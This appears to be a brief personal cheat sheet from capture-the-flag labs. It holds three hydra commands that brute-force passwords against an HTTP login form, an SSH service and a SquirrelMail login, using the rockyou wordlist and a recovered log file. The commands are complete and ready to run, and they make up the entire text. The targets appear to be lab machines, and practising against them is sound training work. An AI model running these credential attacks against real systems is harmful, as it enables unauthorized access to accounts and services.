`hydra -l molly -P /usr/share/wordlists/rockyou.txt 10.10.211.198 http-post-form "/login:username=^USER^&password=^PASS^:F=incorrect" -V`


ssh
`hydra -l molly -P /usr/share/wordlists/rockyou.txt 10.10.211.198 ssh -V `


hydra -l MilesDyson -P Skynet/logs/log1.txt target_ip http-post-form "/squirrelmail/src/redirect.php:login_username=^USER^&secretkey=^PASS^&js_autodetect_results=1&just_logged_in=1:F=ERROR" -V
